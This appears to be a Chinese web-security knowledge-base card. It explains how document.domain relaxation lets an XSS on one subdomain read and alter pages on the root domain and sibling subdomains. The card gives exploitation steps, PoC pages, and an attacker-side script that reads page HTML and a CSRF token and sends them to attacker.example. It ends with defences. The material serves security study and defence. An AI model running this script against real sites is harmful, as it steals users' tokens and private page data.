---
id: web-generic-xss-document-domain-relaxation-subdomain-xss-escalation
title: document.domain 父域放松 + 子域 XSS：参与页面都赋值同一上级域后互为同源，任一子域 XSS 可直接读写根域与兄弟子域（端口归一 null；Chromium 115+ 已移除 setter）
type: scenario
domain: web
path: web/generic/xss
technique: document-domain-relaxation-subdomain-xss-escalation
tags:
- web
- xss
- same-origin-policy
- document-domain
- subdomain
- iframe
- cross-origin
- legacy-browser
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1344
  verified_at: '2026-12-17T04:52:19+08:00'
  notes: '已对照原文全文与14张截图核对：图 03 未设 document.domain 时 iframe.contentWindow.alert(1) 抛 SecurityError；图 04 双方赋值 document.domain=evoa.me 后成功弹出“来自 http://bbb.evoa.me 的页面说: 1”；图 05 MDN 跨源 window 可用方法/属性表；端口重写为 null、双方均须赋值、不影响 XHR/fetch 均与原文一致。已修正一处表述：跨源可访问属性中 location 可写、其余只读（原写“只读属性”）。标题中 Chromium 115+ 移除 setter 为补充的浏览器现状（原文未提，属实且标为边界）。未在浏览器复现。'
url: /docs/web/generic/xss/web-generic-xss-document-domain-relaxation-subdomain-xss-escalation/
draft: false
kb_aliases:
- document.domain 同源放宽
- document.domain 子域同源
- 子域 XSS 跨子域读根域
- document.domain 端口重写为 null
- 跨子域同源继承
- 父域 document.domain 风险
---

## 一句话结论

当根域页面与子域页面为了跨子域通信都执行 `document.domain = '<共同父域>'`（如都设为 `evoa.me`）后，浏览器放宽同源判定，这些不同子域的窗口彼此视为同源、可以访问对方 `document`/DOM；因此攻击者只要在任一参与的子域上拿到 XSS（或控制一个同样设置 `document.domain` 的子域页面），就能以同源身份读取/篡改根域和兄弟子域中的页面与数据（token、表单、CSRF 值、`document.cookie`），把子域 XSS 放大为对主域的攻击。注意：赋值会把端口改写为 `null`，双方必须都设置同一值才能通过校验；`document.domain` 不改变 `XMLHttpRequest`/`fetch` 的同源策略；现代 Chromium 115+ 已移除该 setter，仅旧浏览器/仍支持的环境适用。

## 原理

- **同源判定与 document.domain**：同源由 `(scheme, host, port)` 三元组决定。历史上浏览器提供 `document.domain` 属性：页面可把它设为当前域或当前域的父域（如 `aaa.evoa.me` 只能设为 `aaa.evoa.me` 或 `evoa.me`，不能设为 `bbb.aaa.evoa.me` 或 `aaa.evoa.com`）；当两个窗口同协议、且都把 `document.domain` 设为同一个上级域时，同源检查会认为二者同源。
- **端口被重写为 null**：赋值操作会把源里的端口改写为 `null`。所以只让 `aaa.evoa.me` 设置 `document.domain = 'evoa.me'` 还不能与 `evoa.me` 的页面通信——`evoa.me` 页面也必须赋值一次（设为 `evoa.me`），双方端口同为 `null` 才通过同源检测（原文说明；副作用是同主机不同端口在都设置后也会变同源）。
- **只影响窗口 DOM 访问**：按原文注释，设置 `document.domain` 不会影响 `XMLHttpRequest`/`fetch` 的同源策略（跨域读接口仍受 CORS 限制）；它放开的只是通过 `iframe.contentWindow`、`window.open` 等窗口引用进行的 DOM 访问。未设置/未匹配时跨源 window 仅允许少量方法与属性（`blur/close/focus/postMessage`；`closed/frames/length/location/opener/parent/self/top/window`，其中 location 可写、其余只读），访问 `alert` 等会抛 `SecurityError: Permission denied ... on cross-origin object`。
- **安全风险点**：如果根域为了让子域与之通信而把自身 `document.domain` 设为根域，那么同一可注册域下**任意一个有 XSS 的子域**只要也设置 `document.domain`，就能直接访问根域、以及同样设置了 `document.domain` 的其他子域的 DOM（读取页面内 token、改写内容、操纵表单）；攻击者也可诱导/控制某个子域页面参与。原文明确：“如果某个子域为了和根域通信，根域设置了 document.domain 为根域，那么其他子域如果有 xss 漏洞可以直接跨同源攻击根域和同样设置了 document.domain 的其他子域。”
- **原文实测**：`aaa.evoa.me/1.php` 用 iframe 加载 `bbb.evoa.me/2.php`，未设置时控制台 `iframe.contentWindow.alert(1)` 抛 `SecurityError`；双方都在页面里加 `document.domain = 'evoa.me'` 后，`iframe.contentWindow.alert(1)` 成功在 `http://bbb.evoa.me` 的页面上下文弹出 `1`，证明两个子域已互为同源。

## 触发条件

- 根域或目标兄弟子域页面设置了 `document.domain`（典型值：共同上级域），且攻击者所在子域也能设置同一值；
- 攻击者在同一可注册域的某个子域上有 XSS、内容注入或可控页面（子域接管、子站上传 HTML、被控子域等）；
- 浏览器仍支持 `document.domain` setter（Chromium 115 起已移除 setter，现代 Chrome 不适用；Firefox 或旧内核浏览器可能仍可）；
- 攻击者与目标页面协议相同（同 scheme，`document.domain` 不放宽 scheme）；
- 攻击者能以 iframe 嵌入或 `window.open` 打开目标页面获得窗口引用（可能受 `X-Frame-Options`/CSP `frame-ancestors` 限制）。

## 利用步骤

1. 确认目标根域/子域页面的源码或控制台里有 `document.domain = '<parent>'` 赋值（查看 iframe 通信相关 JS），确定共享的父域。
2. 确认当前浏览器仍支持 `document.domain` setter（在控制台尝试赋值后读取 `document.domain`）。
3. 在可执行 JS 的子域上下文（子域 XSS）中设置 `document.domain = '<parent>'`。
4. 创建 iframe 指向目标根域或兄弟子域页面（例如 `//evoa.me/account`，或原页面已有的 iframe），等待其加载；对方页面也设置相同 `document.domain` 后即同源。
5. 通过 `iframe.contentWindow.document` 读取目标页 DOM、`document.cookie`（非 HttpOnly）、页面内 token 或表单值；也可写入/修改 DOM 或以目标页面上下文发起操作。
6. 外带数据并记录证据；测试结束后清理。

## PoC

```html
<!-- aaa.evoa.me/1.php：父窗口（原文示例） -->
<iframe id='iframe' src="//bbb.evoa.me/2.php"></iframe>
<script>document.domain = "evoa.me";</script>
```

```html
<!-- bbb.evoa.me/2.php：子页面必须同样赋值，双方端口都变为 null 才同源 -->
<h1>123</h1>
<script>document.domain = "evoa.me";</script>
```

```js
// 未设置 document.domain 时（跨源）：
// iframe.contentWindow.alert(1)
// → SecurityError: Permission denied to access property "alert" on cross-origin object
// 双方设置后（同源）：
iframe.contentWindow.alert(1);
// → 弹出「来自 http://bbb.evoa.me 的页面说: 1」
```

```js
// 攻击者视角：从子域 XSS 放大到根域 DOM 读取
document.domain = "evoa.me";
var f = document.createElement("iframe");
f.src = "//evoa.me/account";              // 根域页面（需同样设置 document.domain）
document.body.appendChild(f);
f.onload = function () {
  var html  = f.contentWindow.document.documentElement.innerHTML;
  var token = f.contentWindow.document.querySelector('input[name=csrf_token]')?.value;
  new Image().src = "//attacker.example/collect?html=" + encodeURIComponent(html)
                 + "&token=" + encodeURIComponent(token || "");
};
```

## 变体与关联

- 关联：[[web-generic-xss-service-worker-persistent-response-rewrite]]（该卡用 `document.domain` 跨子域在兄弟子域 iframe 中注册 Service Worker，并注明 Chromium 115 起 `document.domain` 被移除）。
- 关联：[[web-generic-xss-cookie-self-xss-subdomain-domain-cookie-escalation]]（子域 XSS 写 domain Cookie 放大到父域；本卡是经 `document.domain` 获得跨子域 DOM 同源权限，机制不同）。
- 关联：[[web-generic-xss-postmessage-origin-regex-lookalike-domain-bypass]]（推荐的跨源通信替代 postMessage 若 origin 校验不严同样可被形似域名绕过）。
- 关联：[[web-generic-oauth-token-theft-postmessage-proxy-page]]（变体提示：`targetOrigin` 校验 stricter 时可寻找 `document.domain` 放松的页面做父窗口）。
- 变体：同主机不同端口的两页面若都设置 `document.domain`（端口同为 null）也会被视为同源；同注册域下兄弟子域同理。
- 边界：`document.domain` 不影响 XHR/fetch（仍需 CORS）；必须同 schema；必须双方都设置；现代 Chromium 115+ 已默认移除该特性，跨子域链在现代浏览器失效；若一方有 `X-Frame-Options: DENY` 或 CSP `frame-ancestors` 限制，iframe 路径不可达（可尝试 `window.open`）。

## 检测与防御

- 防御：停止使用 `document.domain`；跨子域通信用 `postMessage`（显式指定 `targetOrigin`，接收端精确校验 `e.origin` 与 `e.source`）或经服务端代理/CORS 白名单接口。
- 防御：在根域和所有子域响应 `Origin-Agent-Cluster: ?1`，使 origin-keyed agent cluster 生效、`document.domain` 不可再被改写（现代浏览器）。
- 防御：设置 `X-Frame-Options: DENY/SAMEORIGIN` 与 CSP `frame-ancestors`；敏感 Cookie 加 `HttpOnly`/`SameSite`；对子域做隔离（独立可注册域或严格内容审核），防止低信任子域与主域同站。
- 检测：审计 JS 中 `document.domain` 赋值；静态扫描前端代码与第三方脚本；关注主域下敏感接口是否被来自子域页面的跨域/同源请求访问；子域接管与子域内容注入监控。
- 检测：CSP 报告与浏览器控制台 `SecurityError: Permission denied to access property ... on cross-origin object` 异常可作为同源放宽尝试的线索。
